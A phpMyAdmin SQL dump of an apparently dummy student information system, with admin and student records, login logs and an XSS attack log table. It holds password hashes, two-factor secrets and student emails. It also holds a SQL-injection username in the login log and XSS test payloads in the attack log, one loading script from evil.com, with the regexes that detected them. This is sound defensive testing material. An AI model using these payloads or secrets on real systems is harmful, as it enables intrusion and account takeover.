-- phpMyAdmin SQL Dump
-- version 5.2.1
-- https://www.phpmyadmin.net/
--
-- Host: 127.0.0.1
-- Generation Time: Sep 06, 2025 at 11:10 AM
-- Server version: 10.4.32-MariaDB
-- PHP Version: 8.2.12

SET SQL_MODE = "NO_AUTO_VALUE_ON_ZERO";
START TRANSACTION;
SET time_zone = "+00:00";


/*!40101 SET @OLD_CHARACTER_SET_CLIENT=@@CHARACTER_SET_CLIENT */;
/*!40101 SET @OLD_CHARACTER_SET_RESULTS=@@CHARACTER_SET_RESULTS */;
/*!40101 SET @OLD_COLLATION_CONNECTION=@@COLLATION_CONNECTION */;
/*!40101 SET NAMES utf8mb4 */;

--
-- Database: `sia_dummy`
--

-- --------------------------------------------------------

--
-- Table structure for table `admin`
--

CREATE TABLE `admin` (
  `id` int(11) NOT NULL,
  `username` varchar(50) NOT NULL,
  `password` varchar(255) NOT NULL,
  `two_factor_secret` varchar(32) DEFAULT NULL,
  `two_factor_enabled` tinyint(1) DEFAULT 0,
  `failed_login_attempts` int(11) DEFAULT 0,
  `locked_until` timestamp NULL DEFAULT NULL,
  `last_login` timestamp NULL DEFAULT NULL,
  `created_at` timestamp NOT NULL DEFAULT current_timestamp(),
  `updated_at` timestamp NOT NULL DEFAULT current_timestamp() ON UPDATE current_timestamp()
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

--
-- Dumping data for table `admin`
--

INSERT INTO `admin` (`id`, `username`, `password`, `two_factor_secret`, `two_factor_enabled`, `failed_login_attempts`, `locked_until`, `last_login`, `created_at`, `updated_at`) VALUES
(1, 'admin', '$2y$10$6R41eLe7fnxwVl/xLXWz4O8Rqoqo4vvbzoWpuXjeyQQxOb.DPSfw2', 'a9ca12eebc5d092d847d011ea9eeb9d7', 1, 0, NULL, '2025-09-04 19:32:44', '2025-09-04 19:29:55', '2025-09-04 19:33:13');

-- --------------------------------------------------------

--
-- Table structure for table `blocked_ips`
--

CREATE TABLE `blocked_ips` (
  `id` int(11) NOT NULL,
  `ip_address` varchar(45) NOT NULL,
  `reason` varchar(255) NOT NULL,
  `blocked_at` timestamp NOT NULL DEFAULT current_timestamp(),
  `blocked_until` timestamp NULL DEFAULT NULL,
  `is_active` tinyint(1) DEFAULT 1,
  `created_by` varchar(50) DEFAULT 'system'
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `login_logs`
--

CREATE TABLE `login_logs` (
  `id` int(11) NOT NULL,
  `user_id` varchar(50) NOT NULL,
  `user_type` enum('admin','mahasiswa') NOT NULL,
  `ip_address` varchar(45) NOT NULL,
  `user_agent` text DEFAULT NULL,
  `login_status` enum('success','failed','blocked') NOT NULL,
  `failure_reason` varchar(255) DEFAULT NULL,
  `created_at` timestamp NOT NULL DEFAULT current_timestamp()
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

--
-- Dumping data for table `login_logs`
--

INSERT INTO `login_logs` (`id`, `user_id`, `user_type`, `ip_address`, `user_agent`, `login_status`, `failure_reason`, `created_at`) VALUES
(1, 'admin', 'admin', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', NULL, '2025-09-04 19:30:08'),
(2, 'admin', 'admin', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 19:30:12'),
(3, '21024109', 'mahasiswa', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'Invalid password', '2025-09-04 19:30:17'),
(4, '21024109', 'mahasiswa', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'Invalid password', '2025-09-04 19:30:30'),
(5, 'admin', 'admin', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', NULL, '2025-09-04 19:30:35'),
(6, 'admin', 'admin', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'Added new student: 24022087', '2025-09-04 19:31:07'),
(7, 'admin', 'admin', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 19:31:11'),
(8, '24022087', 'mahasiswa', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', NULL, '2025-09-04 19:31:19'),
(9, '24022087', 'mahasiswa', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 19:31:54'),
(10, 'admin', 'admin', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', NULL, '2025-09-04 19:32:44'),
(11, 'admin', 'admin', '::1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA enabled', '2025-09-04 19:33:13'),
(12, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 19:38:53'),
(13, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 19:38:59'),
(14, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 19:39:13'),
(15, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 19:39:33'),
(16, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 19:47:05'),
(17, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 19:47:13'),
(18, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 19:47:27'),
(19, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 19:47:32'),
(20, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'Invalid password', '2025-09-04 19:47:37'),
(21, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'Invalid password', '2025-09-04 19:47:42'),
(22, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'Invalid password', '2025-09-04 19:47:46'),
(23, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'Invalid password', '2025-09-04 19:47:54'),
(24, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'Invalid password', '2025-09-04 19:47:59'),
(25, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'Account locked', '2025-09-04 19:48:05'),
(26, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 19:48:20'),
(27, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 19:49:13'),
(28, 'admin\' --', '', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'User not found', '2025-09-04 19:49:19'),
(29, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 19:49:35'),
(30, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'Added new student: 24022000', '2025-09-04 19:50:22'),
(31, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 19:50:25'),
(32, '24022000', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', NULL, '2025-09-04 19:50:33'),
(33, '24022000', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 20:03:05'),
(34, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 20:03:19'),
(35, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 20:09:11'),
(36, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 20:09:48'),
(37, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 20:26:01'),
(38, 'unknown', '', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'hCaptcha verification failed', '2025-09-04 20:28:18'),
(39, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 20:28:56'),
(40, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 20:29:08'),
(41, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 20:29:37'),
(42, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 20:31:02'),
(43, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 20:57:46'),
(44, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:00:32'),
(45, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:03:33'),
(46, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:13:59'),
(47, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:14:18'),
(48, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:15:45'),
(49, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:16:05'),
(50, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:17:14'),
(51, 'unknown', '', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'hCaptcha verification failed', '2025-09-04 21:18:24'),
(52, 'unknown', '', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'hCaptcha verification failed', '2025-09-04 21:18:25'),
(53, 'unknown', '', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'hCaptcha verification failed', '2025-09-04 21:18:25'),
(54, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:19:57'),
(55, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:20:10'),
(56, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'failed', 'Invalid 2FA code', '2025-09-04 21:20:38'),
(57, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:21:25'),
(58, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:22:09'),
(59, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:22:51'),
(60, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:23:31'),
(61, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:23:49'),
(62, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:39:58'),
(63, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:40:18'),
(64, 'admin', 'admin', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:40:24'),
(65, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:40:55'),
(66, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', 'User logged out', '2025-09-04 21:41:01'),
(67, '24022087', 'mahasiswa', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'success', '2FA completed', '2025-09-04 21:41:25');

-- --------------------------------------------------------

--
-- Table structure for table `mahasiswa`
--

CREATE TABLE `mahasiswa` (
  `nim` varchar(20) NOT NULL,
  `nama` varchar(100) NOT NULL,
  `password` varchar(255) NOT NULL,
  `email` varchar(100) NOT NULL,
  `alamat` text DEFAULT NULL,
  `status` varchar(50) DEFAULT 'Mahasiswa Aktif',
  `foto` varchar(255) DEFAULT 'img/user.png',
  `two_factor_secret` varchar(32) DEFAULT NULL,
  `two_factor_enabled` tinyint(1) DEFAULT 0,
  `failed_login_attempts` int(11) DEFAULT 0,
  `locked_until` timestamp NULL DEFAULT NULL,
  `last_login` timestamp NULL DEFAULT NULL,
  `created_at` timestamp NOT NULL DEFAULT current_timestamp(),
  `updated_at` timestamp NOT NULL DEFAULT current_timestamp() ON UPDATE current_timestamp()
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

--
-- Dumping data for table `mahasiswa`
--

INSERT INTO `mahasiswa` (`nim`, `nama`, `password`, `email`, `alamat`, `status`, `foto`, `two_factor_secret`, `two_factor_enabled`, `failed_login_attempts`, `locked_until`, `last_login`, `created_at`, `updated_at`) VALUES
('21024109', 'Yulita Tawalujan', '$2y$10$DpGipkhRh0Z6T7J1ltC4JOEI1uoSn/vdueIMN3qk7g9zZrDNvxQC', 'user@gmail.com', 'Politeknik', 'Mahasiswa Aktif', 'img/user.png', NULL, 0, 2, NULL, NULL, '2025-09-04 19:29:55', '2025-09-04 19:30:30'),
('24022000', 'Firman Patuti', '$2y$10$uWYb0zVH7J1WFh66.egKV.z805vDIXkurcrMi4COQPauzgdOBQqiC', 'firmanpatuti@gmail.com', 'Jl. Likupkang', 'Mahasiswa Aktif', 'uploads/24022000_68b9ee8df2e2e.png', NULL, 0, 0, NULL, '2025-09-04 19:50:33', '2025-09-04 19:50:22', '2025-09-04 19:54:53'),
('24022087', 'Wahyu Saputra', '$2y$10$G1PGzroy4jBUzbj5gig1MeM8CTR5bnxAtCWybXf/vlOeI13DuuYjq', 'rianpratama@elektro.polimdo.ac.id', 'Jl. A', 'Mahasiswa Aktif', 'img/user.png', 'bd2cdd57d570db30cda366301fbf5c9d', 1, 5, '2025-09-04 14:02:59', '2025-09-04 19:31:19', '2025-09-04 19:31:07', '2025-09-04 19:47:59');

-- --------------------------------------------------------

--
-- Table structure for table `rate_limiting`
--

CREATE TABLE `rate_limiting` (
  `id` int(11) NOT NULL,
  `ip_address` varchar(45) NOT NULL,
  `attempts` int(11) DEFAULT 1,
  `last_attempt` timestamp NOT NULL DEFAULT current_timestamp() ON UPDATE current_timestamp(),
  `blocked_until` timestamp NULL DEFAULT NULL
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

--
-- Dumping data for table `rate_limiting`
--

INSERT INTO `rate_limiting` (`id`, `ip_address`, `attempts`, `last_attempt`, `blocked_until`) VALUES
(3, '127.0.0.1', 3, '2025-09-04 21:18:25', NULL),
(4, '127.0.0.1', 3, '2025-09-04 21:18:25', NULL);

-- --------------------------------------------------------

--
-- Table structure for table `transkrip`
--

CREATE TABLE `transkrip` (
  `id` int(11) NOT NULL,
  `nim` varchar(20) NOT NULL,
  `kode_matkul` varchar(10) NOT NULL,
  `matkul` varchar(100) NOT NULL,
  `sks` int(11) NOT NULL DEFAULT 0,
  `nilai` varchar(2) NOT NULL,
  `created_at` timestamp NOT NULL DEFAULT current_timestamp()
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

--
-- Dumping data for table `transkrip`
--

INSERT INTO `transkrip` (`id`, `nim`, `kode_matkul`, `matkul`, `sks`, `nilai`, `created_at`) VALUES
(1, '21024109', 'TI401', 'Keamanan Jaringan', 3, 'A', '2025-09-04 19:29:55'),
(2, '21024109', 'TI402', 'Pemrograman Web', 3, 'A', '2025-09-04 19:29:55');

-- --------------------------------------------------------

--
-- Table structure for table `two_factor_access_tokens`
--

CREATE TABLE `two_factor_access_tokens` (
  `id` int(11) NOT NULL,
  `user_id` varchar(50) NOT NULL,
  `user_type` enum('admin','mahasiswa') NOT NULL,
  `session_id` varchar(128) NOT NULL,
  `access_token` varchar(64) NOT NULL,
  `ip_address` varchar(45) NOT NULL,
  `user_agent` text DEFAULT NULL,
  `created_at` timestamp NOT NULL DEFAULT current_timestamp(),
  `expires_at` timestamp NULL DEFAULT NULL,
  `used_at` timestamp NULL DEFAULT NULL,
  `is_active` tinyint(1) DEFAULT 1
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `user_sessions`
--

CREATE TABLE `user_sessions` (
  `id` varchar(128) NOT NULL,
  `user_id` varchar(50) NOT NULL,
  `user_type` enum('admin','mahasiswa') NOT NULL,
  `ip_address` varchar(45) NOT NULL,
  `user_agent` text DEFAULT NULL,
  `created_at` timestamp NOT NULL DEFAULT current_timestamp(),
  `last_activity` timestamp NOT NULL DEFAULT current_timestamp() ON UPDATE current_timestamp(),
  `expires_at` timestamp NULL DEFAULT NULL,
  `is_active` tinyint(1) DEFAULT 1
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

-- --------------------------------------------------------

--
-- Table structure for table `xss_attack_logs`
--

CREATE TABLE `xss_attack_logs` (
  `id` int(11) NOT NULL,
  `attack_type` varchar(50) NOT NULL,
  `risk_level` enum('LOW','MEDIUM','HIGH','CRITICAL') NOT NULL,
  `detected_payload` text NOT NULL,
  `original_input` text NOT NULL,
  `source_parameter` varchar(100) DEFAULT NULL,
  `source_page` varchar(255) DEFAULT NULL,
  `ip_address` varchar(45) NOT NULL,
  `user_agent` text DEFAULT NULL,
  `user_id` varchar(50) DEFAULT NULL,
  `session_id` varchar(128) DEFAULT NULL,
  `referer` varchar(500) DEFAULT NULL,
  `request_method` varchar(10) DEFAULT NULL,
  `request_uri` text DEFAULT NULL,
  `headers` text DEFAULT NULL,
  `timestamp` timestamp NOT NULL DEFAULT current_timestamp(),
  `is_blocked` tinyint(1) DEFAULT 1,
  `false_positive` tinyint(1) DEFAULT 0
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4 COLLATE=utf8mb4_general_ci;

--
-- Dumping data for table `xss_attack_logs`
--

INSERT INTO `xss_attack_logs` (`id`, `attack_type`, `risk_level`, `detected_payload`, `original_input`, `source_parameter`, `source_page`, `ip_address`, `user_agent`, `user_id`, `session_id`, `referer`, `request_method`, `request_uri`, `headers`, `timestamp`, `is_blocked`, `false_positive`) VALUES
(1, 'SCRIPT_INJECTION', 'CRITICAL', '/<script[^>]*>.*alert.*<\\/script>/is', '<script>alert(\"XSS Test\")</script>', 'payload_0', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
(2, 'SCRIPT_INJECTION', 'MEDIUM', '/<script[^>]*>.*?<\\/script>/is | /<script[^>]*>/i', '<script src=\"http://evil.com/xss.js\"></script>', 'payload_1', '/VunlTest-main/xss_attack_simulator.php', '127.0.0.1', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36', 'admin', '4IQIUP8ZQp,FHX4zAKu4JqkO69zdAITUzR3iefyeFuR6xL6o', 'http://dummy.local/VunlTest-main/xss_attack_simulator.php', 'POST', '/VunlTest-main/xss_attack_simulator.php', '{\"HTTP_USER_AGENT\":\"Mozilla\\/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit\\/537.36 (KHTML, like Gecko) Chrome\\/139.0.0.0 Safari\\/537.36\",\"HTTP_REFERER\":\"http:\\/\\/dummy.local\\/VunlTest-main\\/xss_attack_simulator.php\",\"HTTP_ACCEPT\":\"text\\/html,application\\/xhtml+xml,application\\/xml;q=0.9,image\\/avif,image\\/webp,image\\/apng,*\\/*;q=0.8,application\\/signed-exchange;v=b3;q=0.7\",\"HTTP_ACCEPT_LANGUAGE\":\"en-US,en;q=0.9\",\"HTTP_ACCEPT_ENCODING\":\"gzip, deflate\",\"HTTP_CONNECTION\":\"keep-alive\",\"HTTP_CACHE_CONTROL\":\"max-age=0\"}', '2025-09-04 20:58:08', 1, 0),
